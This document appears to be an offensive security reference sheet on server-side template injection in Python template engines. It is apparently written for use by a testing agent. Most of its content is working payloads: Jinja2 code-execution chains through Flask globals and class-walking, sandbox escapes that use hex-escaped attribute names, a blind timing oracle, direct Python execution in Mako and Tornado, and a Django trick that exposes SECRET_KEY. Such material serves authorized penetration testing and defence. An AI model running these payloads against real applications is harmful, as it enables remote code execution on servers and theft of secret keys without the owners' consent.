# SSTI — Python engines (Jinja2, Mako, Tornado, Django)

## Jinja2 (Flask; also LLM chat templates — see `skill_ref('llm-testing-supply-chain', 'deserialization')`)

**Mechanism** — Jinja2 blocks direct builtins, but any reachable object exposes the whole Python object
graph through dunder attributes: walk a string/class → `__class__` → `__mro__`/`__base__` →
`__subclasses__()` to a class whose `__init__.__globals__` (or a loaded `os`/`subprocess`) reaches exec.
Flask also exposes convenient globals (`config`, `request`, `cycler`, `lipsum`, `self`).

```
{{7*7}}                                   # 49 → evaluation; {{7*'7'}} → 7777777 confirms Jinja (not Twig)
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}   # enumerate classes; find subprocess.Popen / os._wrap_close
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}
```

**Sandbox escape** — `SandboxedEnvironment` blocks `__`-attribute access in modern versions; reach it
via `|attr()` with hex/unicode-escaped names and bracket indexing, and filter chains:
```
{{ ''['\x5f\x5fclass\x5f\x5f']['\x5f\x5fmro\x5f\x5f'][1]... }}
{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')... }}
{{ (lipsum|attr('__globals__')).os.popen('id').read() }}
```
Which global (`config`/`request`/`cycler`/`lipsum`/`self`) is reachable varies by Flask/Jinja version —
try the known ones, else walk `__subclasses__()`.

**Blind oracle** — no output channel? force the result into a traceback (`{{ ...|int }}` on the popen
string) so it surfaces in the 500, or timing `{{ (cycler|attr('__init__')|attr('__globals__')).os.popen('sleep 5').read() }}`.

## Mako

**Mechanism** — Mako allows arbitrary Python by design; no sandbox.
```
${7*7}
<%! import os %>${ os.popen('id').read() }
<% import os; x = os.popen('id').read() %>${ x }
${ self.module.cache.util.os.system('id') }
```

## Tornado

```
{% import os %}{{ os.popen('id').read() }}
```

## Django templates

**Signal:** `{{7*7}}` raises `TemplateSyntaxError: Could not parse the remainder`; `{{7|add:7}}` → `14`.
**Test:** no Python expressions and no `_` attributes, so read the context: `{% debug %}` lists it and the imported
modules. Empty means `DEBUG=False` (from 4.0.2, 3.2.12 and 2.2.27; older versions print it all the same): ask for names
blind. Where a settings object is in the context:
```
{% debug %}
{{ settings.SECRET_KEY }}
```
**Proof:** the value of a setting or context object the page never shows. What a `SECRET_KEY` forges:
`skill_ref('web-config', 'framework-debug-python-ndays')`.
